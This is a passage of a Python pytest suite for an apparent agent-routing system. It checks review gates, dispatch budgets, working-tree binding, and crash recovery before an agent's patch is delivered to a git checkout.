                            clients.codex_item("agent_message", text=one["say"]),
                            clients.codex_done(),
                        ],
                    }
                    for one in said
                ]
            },
        )
        before = _seen(here.repository)
        submitted = here.served.submit(here.request("Write docs/a.md twice."))
        here.run(submitted.run_id)
        return here.served.result(submitted.run_id), here, before

    held, here, before = run("abstained", '{"verdict": "abstain", "findings": []}')
    assert held.status == "blocked" and held.delivery is None
    assert "missing_independent_review" in {blocker.code for blocker in held.blockers}
    assert _seen(here.repository) == before
    assert ("write-working-tree", None) not in here.ledger.run(held.run_id).actions
    done, here, _ = run("approved", approve)
    assert done.status == "completed", (done.blockers, done.error)
    assert done.delivery is not None and done.delivery.state == "applied"
    assert (here.repository / "docs" / "a.md").read_text() == "Second.\n"
    assert {"review-first", "review"} <= {one.node for one in done.agent_runs}


def test_a_plan_with_more_steps_than_the_dispatches_left_never_starts(tmp_path: Path) -> None:
    """Classifying and planning took two places: the four steps of a split plan (two writers
    and the reviews they owe) and the assessment of its final diff need five more. With fewer
    none is started, and the budget is why; a plan that is only returned needs none."""
    split = _plan(
        _writer("first", "Write FIRST."),
        _writer("second", "Write SECOND.", after=("first",)),
    )

    def run(places: int, mode: str = "execute") -> Any:
        here = machine(
            tmp_path / f"{mode}-{places}",
            writes={},
            writes_if=[
                {"seen": "Write FIRST.", "writes": {"docs/a.md": "First.\n"}},
                {"seen": "Write SECOND.", "writes": {"docs/a.md": "Second.\n"}},
            ],
            plan=split,
            codex=REVIEWS,
        )
        policy = yaml.safe_load((here.repository / POLICY_FILE).read_text(encoding="utf-8"))
        policy["budget"]["max_agent_runs"] = places
        _yaml(here.repository / POLICY_FILE, policy)
        _git(here.repository, "commit", "-q", "-am", f"{places} dispatches")
        submitted = here.served.submit(here.request("Write docs/a.md twice.", mode=mode))
        here.run(submitted.run_id)
        return here.served.result(submitted.run_id)

    for places in (3, 5, 6):
        result = run(places)
        assert result.status == "blocked"
        assert [one.node for one in result.agent_runs] == ["classify", "plan"]
        assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]
        said = (
            "the plan has 4 nodes; the budget allows 3 dispatches"
            if places == 3
            else f"the plan has 4 nodes, and its final diff one assessment; the run has "
            f"{places - 2} of the {places}"
        )
        assert said in result.blockers[0].message
    done = run(7)
    assert done.status == "completed", (done.blockers, done.error)
    assert [one.node for one in done.agent_runs][-1] == "reassess"
    returned = run(5, "plan")
    assert returned.status == "completed" and returned.plan is not None
    assert len(returned.plan.nodes) == 4


def test_a_patch_whose_file_cannot_be_written_is_handed_over_all_the_same(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import executor

    def refused(*_: Any) -> str:
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(executor, "_patch_file", refused)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.patch.file is None and result.delivery is None
    assert [blocker.code for blocker in result.blockers] == ["router_error"]
    assert "patch file is not written" in result.blockers[0].message
    [kept] = here.ledger.artifacts(submitted.run_id)
    assert kept.digest == result.patch.subject.diff_digest
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


def _after_the_gate(monkeypatch: pytest.MonkeyPatch, then: Callable[[], None]) -> None:
    """Do something right after the gate's acceptance is recorded, before the delivery."""
    record = SqliteLedger.record_gate

    def recorded(self: Any, run_id: str, decision: Any) -> None:
        record(self, run_id, decision)
        then()

    monkeypatch.setattr(SqliteLedger, "record_gate", recorded)


def _not_delivered(result: Any, here: Machine, said: str) -> None:
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "failed"
    assert said in result.delivery.explanation, result.delivery.explanation
    assert [blocker.code for blocker in result.blockers] == ["delivery_failed"]


def test_a_working_tree_no_longer_bound_when_it_would_be_written_is_not(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The destination is bound again right before the patch is written into it."""
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    here: Machine | None = None

    def unbind() -> None:
        assert here is not None
        bindings = yaml.safe_load((here.directory / BINDINGS_FILE).read_text())
        bindings["projects"][0]["workspaces"][0]["path"] = str(elsewhere)
        _yaml(here.directory / BINDINGS_FILE, bindings)

    _after_the_gate(monkeypatch, unbind)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    _not_delivered(result, here, "no longer bound")
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


def _swapped_tree(here: Machine, tmp_path: Path) -> Path:
    """Put another directory under the checkout's name, with the same files and the same .git:
    the project still binds it, and it is not the directory the run was accepted for."""
    aside = tmp_path / "aside"
    here.repository.rename(aside)
    here.repository.mkdir()
    (aside / ".git").rename(here.repository / ".git")
    for name in ("docs", ".agent-router"):
        subprocess.run(["cp", "-a", str(aside / name), str(here.repository / name)], check=True)
    return aside


def _refs(git_dir: Path) -> str:
    return subprocess.run(
        ["git", "--git-dir", str(git_dir), "for-each-ref", "--format=%(refname)"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout


def test_only_the_working_tree_the_run_was_accepted_for_is_written(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    here: Machine | None = None
    moved: list[Path] = []

    def swap() -> None:
        assert here is not None
        moved.append(_swapped_tree(here, tmp_path))

    _after_the_gate(monkeypatch, swap)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    _not_delivered(result, here, "not the directory the run was accepted for")
    [aside] = moved
    for root in (here.repository, aside):
        assert (root / "docs" / "README.md").read_text().endswith("teh disks.\n")


def test_the_patch_is_written_through_the_directory_that_was_opened_whatever_its_name_becomes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The checkout is swapped once its root is opened: the patch goes to the one opened."""
    from agent_router.ledger import delivery

    write = delivery._write
    here: Machine | None = None
    moved: list[Path] = []

    def swapping(root: int, *rest: Any) -> Any:
        assert here is not None
        moved.append(_swapped_tree(here, tmp_path))
        return write(root, *rest)

    monkeypatch.setattr(delivery, "_write", swapping)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None and result.delivery.state == "applied"
    [aside] = moved
    fixed = "The monitoring role checks the disks.\n"
    assert (aside / "docs" / "README.md").read_text() == fixed
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


def test_a_run_accepted_without_its_working_tree_recorded_writes_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger.store import WORKTREE_NOTE

    submit = SqliteLedger.submit

    def unkept(self: Any, *arguments: Any, notes: Any = None, **named: Any) -> Any:
        notes = {name: body for name, body in (notes or {}).items() if name != WORKTREE_NOTE}
        return submit(self, *arguments, notes=notes, **named)

    monkeypatch.setattr(SqliteLedger, "submit", unkept)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    _not_delivered(result, here, "not recorded when the run was accepted")
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


def test_the_working_tree_is_recorded_when_the_run_is_accepted(here: Machine) -> None:
    from agent_router.ledger.store import WORKTREE_NOTE

    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    recorded = GitDirectory.from_json(here.ledger.read_note(submitted.run_id, WORKTREE_NOTE))
    status = here.repository.stat()
    assert recorded == GitDirectory(str(here.repository), status.st_dev, status.st_ino)


def _restarted(here: Machine) -> Executor:
    """A supervisor's executor after a restart: its configuration read again from disk."""
    return Executor(
        ledger=here.ledger,
        budgets=here.budgets,
        configuration=Configuration(ConfigStore(here.directory)),
        state_dir=here.state,
        adapters={"claude-code": ClaudeCode},
        question_seconds=60,
        work_seconds=60,
        reload=here.store.reload,
    )


def test_a_queued_run_goes_only_to_the_repository_it_was_accepted_for(tmp_path: Path) -> None:
    """The checkout and its commit stay; git keeps them elsewhere since the run was accepted."""
    here = machine(tmp_path)
    request = here.request("Fix the typo in docs/README.md.")
    submitted = here.served.submit(request)
    kept = here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE)
    accepted = GitDirectory.from_json(kept)
    assert accepted is not None and accepted.path == str(here.repository / ".git")
    moved = tmp_path / "moved-git"
    (here.repository / ".git").rename(moved)
    (here.repository / ".git").write_text(f"gitdir: {moved}\n")
    # Asked again under the same key, the request leads to another git directory: the run
    # is not its answer (ADR 0024), and keeps what it was accepted with.
    with pytest.raises(Refused) as refused:
        here.served.submit(request)
    assert refused.value.error.code is ErrorCode.PROJECT_NOT_AUTHORIZED
    assert here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE) == kept
    _restarted(here).execute(submitted.run_id, threading.Event())
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert "not the one it was accepted for" in result.error.message
    assert _refs(moved).splitlines() == ["refs/heads/master"]


def test_a_queued_run_without_its_repository_kept_is_not_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run an earlier router accepted without keeping where its commits go."""
    submit = SqliteLedger.submit

    def unkept(self: Any, *arguments: Any, notes: Any = None, **named: Any) -> Any:
        return submit(self, *arguments, **named)

    monkeypatch.setattr(SqliteLedger, "submit", unkept)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    assert here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE) is None
    _restarted(here).execute(submitted.run_id, threading.Event())
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert "none was kept with it" in result.error.message
    assert _refs(here.repository / ".git").splitlines() == ["refs/heads/master"]


def test_work_whose_diff_is_too_large_to_keep_is_in_the_run_s_repository_and_its_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import artifacts

    monkeypatch.setattr(artifacts, "MAX_BYTES", 10)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None and result.delivery is None
    [blocker] = result.blockers
    assert blocker.code == "router_error" and "is not kept" in blocker.message
    head = _run_git(here, submitted.run_id, "rev-parse", f"refs/heads/autoroute/{submitted.run_id}")
    assert f"its work is the commit {head} in the run's repository" in blocker.message
    file = here.state / "runs" / submitted.run_id / f"{submitted.run_id}.patch"
    assert f"the patch is {file}" in blocker.message
    assert "+The monitoring role checks the disks." in file.read_text()
    _no_branch(here)


class _Stopped(BaseException):
    """The supervisor's process ends here."""


def _stopped_after_the_patch(monkeypatch: pytest.MonkeyPatch) -> Callable[[], None]:
    """The supervisor ends right after the patch and its file are recorded. Returns the undo."""
    from agent_router.ledger.executor import HANDOVER_PATCH

    note = SqliteLedger.note

    def stopped(self: Any, run_id: str, name: str, body: str) -> None:
        note(self, run_id, name, body)
        if name == HANDOVER_PATCH:
            raise _Stopped

    monkeypatch.setattr(SqliteLedger, "note", stopped)
    return lambda: monkeypatch.setattr(SqliteLedger, "note", note)


def test_a_run_stopped_after_its_hand_over_ends_with_it_on_the_next_start(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    undo = _stopped_after_the_patch(monkeypatch)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    assert here.served.status(submitted.run_id).state == "running"
    undo()
    # The next supervisor: hand-overs first, then the ledger's recovery, then the budgets.
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is None and result.delivery is None
    assert "before the gate decided" in result.blockers[0].message
    assert result.patch.file is not None
    assert f"the patch is {result.patch.file}" in result.blockers[0].message
    head = result.patch.subject.head_revision
    assert f"its work is the commit {head} in the run's repository" in result.blockers[0].message
    _ended(here, submitted.run_id)
    # Nothing was dispatched again, and nothing written into the tree.
    assert "reassess" not in _nodes(result)
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")


def _two_files(tmp_path: Path) -> Machine:
    # Two writers split the task: each part and all of it are reviewed, by Codex (ADR 0022).
    return machine(
        tmp_path,
        writes={},
        plan={
            "contract_version": "1",
            "nodes": [_fixing("a"), _fixing("b")],
            "rationale": "Two files that nothing shares.",
        },
        codex=REVIEWS,
        writes_if=[
            {"seen": f"match: docs/{name}.md.", "writes": {f"docs/{name}.md": f"{name} fixed\n"}}
            for name in ("a", "b")
        ],
    )


def test_a_restart_during_the_delivery_says_what_is_in_the_tree(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    place = delivery._place
    written: list[str] = []

    def stopped(root: int, step: Any, stage: str, done: Any) -> None:
        if written:
            raise _Stopped
        place(root, step, stage, done)
        written.append(stage)

    monkeypatch.setattr(delivery, "_place", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(delivery, "_place", place)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "failed"
    # The file written, and the tree's former version of it, kept beside it under its stage name.
    [former] = written
    assert result.delivery.paths == ("docs/a.md",) and result.delivery.left == (former,)
    assert "docs/a.md (written)" in result.delivery.explanation
    assert (here.repository / former).read_text() == "Alpha has a typo: teh.\n"
    # The outcome of the external action is what the tree shows.
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "confirmed"
    assert [blocker.code for blocker in result.blockers] == ["router_error", "delivery_failed"]
    assert "while the accepted patch was written" in result.blockers[0].message
    # Nothing is written again: docs/b.md stays as it was.
    assert (here.repository / "docs" / "a.md").read_text() == "a fixed\n"
    assert (here.repository / "docs" / "b.md").read_text() == "Beta has a typo: teh.\n"


def test_a_restart_after_the_whole_delivery_says_it_was_applied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import executor

    deliver = executor.deliver

    def stopped(**named: Any) -> Any:
        deliver(**named)
        raise _Stopped

    monkeypatch.setattr(executor, "deliver", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(executor, "deliver", deliver)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert result.delivery is not None and result.delivery.state == "applied"
    assert result.delivery.paths == ("docs/a.md", "docs/b.md")
    assert [blocker.code for blocker in result.blockers] == ["router_error"]


def test_a_split_an_earlier_version_accepted_keeps_its_delivery_after_the_upgrade(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The version before ADR 0022 reviewed a split only by the policy's risk, accepted it,
    applied the patch, and stopped before the run's end was recorded. The next version ends
    the run by the decision on record, under the rules it was made under: the patch and its
    delivery stay. A decision it makes itself is held to the new rules (ADR 0022)."""
    from agent_router.contracts import plan as plans
    from agent_router.contracts import result as results
    from agent_router.ledger import executor
    from agent_router.routing import planning
    from agent_router.routing import schedule as schedules

    deliver = executor.deliver

    def stopped(**named: Any) -> Any:
        deliver(**named)
        raise _Stopped

    # The earlier version: no plan is split.
    earlier = [plans, planning, schedules, results]
    for module in earlier:
        monkeypatch.setattr(module, "split", lambda nodes: False)
    monkeypatch.setattr(executor, "deliver", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    held = here.ledger.run(submitted.run_id)
    assert held.gate is not None and held.gate.decision == "accepted"
    assert not any(one.node.startswith("review-") for one in held.agent_runs.values())
    # The next version starts.
    monkeypatch.undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "applied"
    assert [blocker.code for blocker in result.blockers] == ["router_error"]
    # A new decision is held to the new rules: the same result is no new end.
    with pytest.raises(ValidationError, match="review"):
        TaskResult.parse(result.model_dump(mode="json"))


def test_an_account_ends_with_the_registry_its_run_kept_whatever_changed_since(
    tmp_path: Path,
) -> None:
    from agent_router.budget.account import BudgetError

    here = machine(tmp_path)
    finish = here.budgets.finish
    failed: list[str] = []

    def failing(*arguments: Any, **options: Any) -> Any:
        if not failed:
            failed.append("once")
            raise BudgetError("the disk is full")
        return finish(*arguments, **options)

    here.budgets.finish = failing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert here.budgets.account(submitted.run_id).ended is None
    trusted = here.directory / TRUSTED_POLICY_FILE
    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    _yaml(trusted, document)
    here.executor_again().reconcile()
    assert here.budgets.account(submitted.run_id).ended is not None


def test_findings_are_shown_only_within_the_context_s_budget(tmp_path: Path) -> None:
    look = {
        "id": "look",
        "role": "investigator",
        "title": "Find the magic word",
        "instructions": "LOOK: find the word the writer needs.",
        "write_scope": [],
        "capabilities": ["read-repo"],
    }
    here = machine(
        tmp_path,
        writes={},
        token_budget=8_000,
        plan=_plan(look, _writer("write", "WRITE: put the word in docs/a.md.", after=("look",))),
        says_if=[{"seen": "LOOK:", "says": "The magic word is PLUGH. " + "word " * 3_000}],
        writes_if=[{"seen": "PLUGH", "writes": {"docs/a.md": "PLUGH\n"}}],
    )
    submitted = here.served.submit(here.request("Put the word in docs/a.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Known once the finding is: the step is blocked before anything is held for it.
    assert "write" not in _nodes(result)
    [blocker] = [one for one in result.blockers if "node 'write'" in one.message]
    assert blocker.code == "policy_denied" and "do not fit" in blocker.message
    holds = here.budgets.account(submitted.run_id).holds
    assert not [hold for hold in holds if "write" in hold.agent_run_id]
    assert not [
        seen for seen in clients.seen(here.program) if seen["input"] and "WRITE:" in seen["input"]
    ]


def test_a_finding_is_cut_within_its_bound(tmp_path: Path) -> None:
    from agent_router.contracts.redaction import tokens
    from agent_router.ledger import executor as executing

    runner = object.__new__(executing._Runner)
    runner._found = {}
    runner._said = set()
    runner._run = type("R", (), {"run_id": "run_" + "1" * 32})()
    runner._executor = type("E", (), {"_ledger": type("L", (), {"note": print})()})()
    attempt = type("A", (), {"run": type("AR", (), {"agent_run_id": "arun_1"})()})()
    node = type("N", (), {"id": "look"})()
    runner._keep_found(attempt, node, "é" * executing.FOUND_TOKENS)  # type: ignore[arg-type]
    kept = runner._found["look"]
    assert tokens(kept) <= executing.FOUND_TOKENS and kept.endswith(executing.CUT)
    runner._keep_found(attempt, node, "  ")  # type: ignore[arg-type]
    assert runner._found["look"] == "(it reported nothing)"


def test_work_that_cannot_be_read_is_held_high_in_the_one_assessment_the_run_carries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    diff = workspaces.Workspaces.diff
    calls: list[str] = []

    def once(self: Any, base: str, head: str) -> bytes:
        calls.append(head)
        if len(calls) == 1:
            raise workspaces.WorkspaceError("the disk hiccuped")
        return diff(self, base, head)

    monkeypatch.setattr(workspaces.Workspaces, "diff", once)
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            {
                **_writer("second", "SECOND: polish docs/b.md.", after=("first",)),
                "write_scope": ["docs/b.md"],
            },
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "writes": {"docs/b.md": "Beta.\n"}},
        ],
        # The split is reviewed (ADR 0022); work held high has no reviewer, as before.
        codex=REVIEWS,
        registry=_codex_reviews_to_medium,
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.risk is not None and result.risk.effective.risk == "high"
    if result.patch is not None:
        assert result.risk.subject.digest == result.patch.subject.diff_digest
    for blocker in result.blockers:
        for level in ("low", "medium", "critical"):
            assert f"at {level} risk" not in blocker.message, blocker.message


def test_a_supervisor_serves_only_the_person_it_was_started_for(here: Machine) -> None:
    from agent_router.ledger.supervise import local

    retired = threading.Event()
    alice = Principal(id="alice", tenant="acme", auth="local_process")
    served = Served(
        here.ledger,
        here.configuration,
        alice,
        lambda: datetime.now(UTC),
        accepted=here.accepted.append,
        cancelled=lambda _: None,
        seen=lambda: None,
        reload=here.store.reload,
        principal_now=lambda: local(here.store.current),
        retire=retired.set,
    )
    submitted = served.submit(here.request("Fix the typo in docs/README.md."))
    assert served.status(submitted.run_id).run_id == submitted.run_id
    # The operator binds another person to the machine's local process.
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["identities"] = [{"principal": "bob", "tenant": "acme"}]
    _yaml(bindings, document)
    for asked in (
        lambda: served.status(submitted.run_id),
        lambda: served.result(submitted.run_id),
        lambda: served.cancel(submitted.run_id),
        lambda: served.submit(here.request("Fix the typo in docs/README.md.", key="key-0002")),
    ):
        with pytest.raises(Refused) as refused:
            asked()
        assert refused.value.error.code == "router_unavailable"
    assert retired.is_set()
    # Nothing was done for the new person through the old supervisor: the run was not cancelled.
    assert here.served.status(submitted.run_id).state == "accepted"


def test_a_run_stopped_after_its_gate_decided_ends_with_the_decision(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    record = here.ledger.record_gate

    def stopped(run_id: str, decision: Any) -> None:
        record(run_id, decision)
        raise _Stopped

    here.ledger.record_gate = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.patch is not None, (result.status, result.error)
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.status == "blocked"
    assert "after the gate decided (accepted)" in result.blockers[0].message
    _ended(here, submitted.run_id)


# --- review round 3 ----------------------------------------------------------------------------


def _restart(here: Machine) -> None:
    """What a supervisor does at its start: holds, hand-overs and recovery, run by run; then
    budgets."""
    again = here.executor_again()
    again.salvage()
    again.reconcile()


class _HeldClaude(ClaudeCode):
    """Claude Code as if it could be held to a dispatch's token limits: a paid model may be
    chosen and held on it."""

    def capabilities(self) -> Any:
        return replace(super().capabilities(), token_limits=True)


def test_a_hold_never_launched_is_given_back_after_a_restart(tmp_path: Path) -> None:
    here = machine(tmp_path, registry=_metered, adapters={"claude-code": _HeldClaude})
    reserve = here.budgets.reserve

    def stopped(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        if agent_run.node == "implement":
            raise _Stopped
        return held

    here.budgets.reserve = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", budget="3.00"))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    _restart(here)
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    [implement] = [one for one in result.agent_runs if one.node == "implement"]
    assert implement.state == "cancelled"
    hold = here.budgets.account(submitted.run_id).hold(implement.agent_run_id)
    assert hold is not None and not hold.launched
    assert (hold.state, hold.counted_usd) == ("released", 0)


def test_a_restart_after_the_gate_reports_the_risk_it_decided_at(tmp_path: Path) -> None:
    text = "".join(f"Line {number} of an ordinary document.\n" for number in range(40_000))
    here = machine(tmp_path, writes={"docs/README.md": text})
    record = here.ledger.record_gate

    def stopped(run_id: str, decision: Any) -> None:
        record(run_id, decision)
        raise _Stopped

    here.ledger.record_gate = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.gate is not None and result.gate.decision == "blocked"
    assert result.risk is not None and result.risk.effective.risk == "high"
    assert result.patch is not None
    assert result.risk.subject.digest == result.patch.subject.diff_digest
    assert "after the gate decided (blocked)" in result.blockers[0].message
    assert "missing_independent_review" in [blocker.code for blocker in result.blockers]


def test_a_restart_after_a_partial_hand_over_keeps_what_blocked_the_work(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    undo = _stopped_after_the_patch(monkeypatch)
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: polish docs/a.md.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "exit": 3},
        ],
        codex=REVIEWS,
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    codes = [blocker.code for blocker in result.blockers]
    # What blocked the work is there besides the restart's own word.
    assert len(codes) >= 2 and codes[0] == "router_error", result.blockers


def test_a_restart_that_cannot_find_the_working_tree_leaves_the_write_unknown_and_writes_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    place = delivery._place

    def stopped(*_: Any) -> None:
        raise _Stopped

    monkeypatch.setattr(delivery, "_place", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(delivery, "_place", place)
    here.repository.rename(here.repository.with_name("moved"))
    _restart(here)
    result = here.served.result(submitted.run_id)
    # What the write left is not known: the run is blocked by that, and the person keeps the
    # patch and its file, and what the tree showed.
    assert result.status == "blocked" and result.patch is not None
    assert result.patch.file is not None and Path(result.patch.file).is_file()
    assert result.delivery is not None and result.delivery.state == "failed"
    assert "docs/README.md (unknown)" in result.delivery.explanation
    codes = [blocker.code for blocker in result.blockers]
    assert codes == ["router_error", "delivery_failed", "uncertain_external_action"]
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "uncertain"
    moved = here.repository.with_name("moved")
    assert (moved / "docs" / "README.md").read_text().endswith("teh disks.\n")


def _from(name: str) -> bool:
    import sys

    frame = sys._getframe(2)
    return frame.f_code.co_name == name


def test_a_run_branch_that_cannot_be_read_is_not_taken_for_no_change(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    head = workspaces.Workspaces.head

    def failing(self: Any) -> str:
        if _from("_formed"):
            raise workspaces.WorkspaceError("git for-each-ref failed with status 128")
        return head(self)

    monkeypatch.setattr(workspaces.Workspaces, "head", failing)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["router_error"]
    assert "could not be read" in result.blockers[0].message


def test_a_diff_that_cannot_be_read_leaves_the_commit_in_the_run_s_repository(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    diff = workspaces.Workspaces.diff

    def failing(self: Any, base: str, head: str) -> bytes:
        if _from("_formed"):
            raise workspaces.WorkspaceError("git diff failed with status 128")
        return diff(self, base, head)

    monkeypatch.setattr(workspaces.Workspaces, "diff", failing)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    [blocker] = result.blockers
    head = _run_git(here, submitted.run_id, "rev-parse", f"refs/heads/autoroute/{submitted.run_id}")
    assert "could not be read" in blocker.message
    git_dir = here.state / "runs" / submitted.run_id / "git"
    assert f"commit {head} in the run's repository {git_dir}" in blocker.message
    # No file is named for a diff nobody read.
    assert "the patch is" not in blocker.message
    _no_branch(here)


# --- the person's own sources (ADR 0026) ---------------------------------------------------------


def _said(arguments: dict[str, Any]) -> dict[str, Any]:
    return {"said": arguments}


#: The person's gateway: reads, a write and the router's own front end, with no credential.
PERSON = {
    "jira": {"getJiraIssue": _said, "addCommentToJiraIssue": _said},
    "openviking": {"read": _said},
    "agent-router": {"task_status": _said},
}


def _clients_started(here: Machine) -> list[dict[str, Any]]:
    return [seen for seen in clients.seen(here.program) if "--print" in seen["arguments"]]


def test_a_writer_reads_the_person_s_sources_through_the_router_and_a_classifier_does_not(
    tmp_path: Path,
) -> None:
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    started = _clients_started(here)
    assert {
